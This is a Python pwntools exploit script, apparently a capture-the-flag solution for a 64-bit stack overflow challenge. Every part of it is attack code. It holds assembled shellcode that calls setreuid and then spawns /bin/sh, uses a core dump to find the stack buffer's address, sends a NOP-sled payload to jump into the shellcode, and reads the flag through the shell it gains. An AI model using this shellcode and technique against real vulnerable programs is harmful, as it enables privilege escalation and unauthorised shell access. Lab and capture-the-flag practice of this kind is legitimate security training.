from pwn import *
import os, re

context.arch = 'amd64'
binary_path = './stack-ovfl-where-64-2'

# Standard 64 bit shellcode from previous challenges
shellcode = asm('''
    .att_syntax
    
    push $108
    pop %rax
    syscall
    
    mov %rax, %rdi
    mov %rax, %rsi
    push $114
    pop %rax
    syscall

    xor %rsi, %rsi
    xor %rdx, %rdx
    
    push %rdx
    movabs $0x68732f2f6e69622f, %rax
    push %rax
    
    mov %rsp, %rdi
    push $59
    pop %rax
    syscall
''')

# Locate where the buffer lands
pattern = cyclic(1000)
io = process(binary_path)
io.sendline(b"4141414141414141\n" + pattern)
io.wait()

# Find the address of the input
core = io.corefile
addrs = list(core.search(pattern))
buffer_addr = [a for a in addrs if a < 0x700000000000][0]

target_jump = buffer_addr + 32

io = process(binary_path)

payload = hex(target_jump).encode() + b"\n" # Target address
payload += b"\x90"*200 # padding
payload += shellcode

io.sendline(payload)

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag)
